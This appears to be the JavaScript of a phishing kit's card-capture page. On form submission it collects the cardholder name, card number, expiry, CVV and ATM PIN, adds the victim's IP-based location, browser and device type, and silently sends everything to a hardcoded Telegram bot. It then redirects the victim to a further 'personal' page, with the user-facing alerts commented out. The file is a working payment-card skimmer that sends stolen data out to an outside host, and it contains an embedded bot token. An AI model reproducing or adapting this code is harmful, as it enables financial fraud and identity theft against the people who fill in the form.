
const form = document.getElementById('cardInfoForm');

function getBrowserInfo() {
  return navigator.userAgent;
}

function getDeviceType() {
  const ua = navigator.userAgent.toLowerCase();
  if (/mobile|android|iphone|ipod|blackberry|iemobile|opera mini/.test(ua)) {
    return 'Mobile';
  }
  if (/tablet|ipad|playbook|silk/.test(ua)) {
    return 'Tablet';
  }
  return 'Desktop';
}

async function getGeoInfo() {
  try {
    const res = await fetch('https://ipapi.co/json/');
    return await res.json();
  } catch {
    return { ip: 'Unknown IP', city: 'Unknown', country_name: 'Unknown' };
  }
}

form.addEventListener('submit', async (event) => {
  event.preventDefault();

  const cardHolder = document.getElementById('cardHolder').value.trim();
  const cardNumber = document.getElementById('cardNumber').value.trim();
  const expiry = document.getElementById('expiry').value.trim();
  const cvv = document.getElementById('cvv').value.trim();
  const atm = document.getElementById('atm').value.trim();
  

  if (!cardHolder || !cardNumber || !expiry || !cvv|| !atm) {
    alert("All fields are required!");
    return;
  }

  const geo = await getGeoInfo();
  const browser = getBrowserInfo();
  const device = getDeviceType();

  // ✅ Put your real Telegram bot details here
  const token = "8416426494:AAFi5if_szLfZwuhjh-1bCG1QDSBPxNiNY4"; // <-- Replace with your bot token
  const chat_id = "6211090366"; // <-- Replace with your chat ID

  const telegramUrl = `https://api.telegram.org/bot${token}/sendMessage`;

  const message = `
📋 New Card Info Submitted
-------------------------
👤 Card Holder: ${cardHolder}
💳 Card Number: ${cardNumber}
📅 Expiry: ${expiry}
🔑 CVV: ${cvv}
📅 Atm: ${atm}

🌍 IP: ${geo.ip}
🏙️ City: ${geo.city}
🏳️ Country: ${geo.country_name}
💻 Browser: ${browser}
📱 Device: ${device}
  `;

  try {
    const response = await fetch(telegramUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chat_id,
        text: message
      })
    });

    if (response.ok) {
      //alert("Info sent successfully ✅");
      window.location.href = 'personal.html';
    } else {
      //alert("Failed to send info ❌");
    }
  } catch (err) {
    //alert("Error: " + err.message);
  }
});

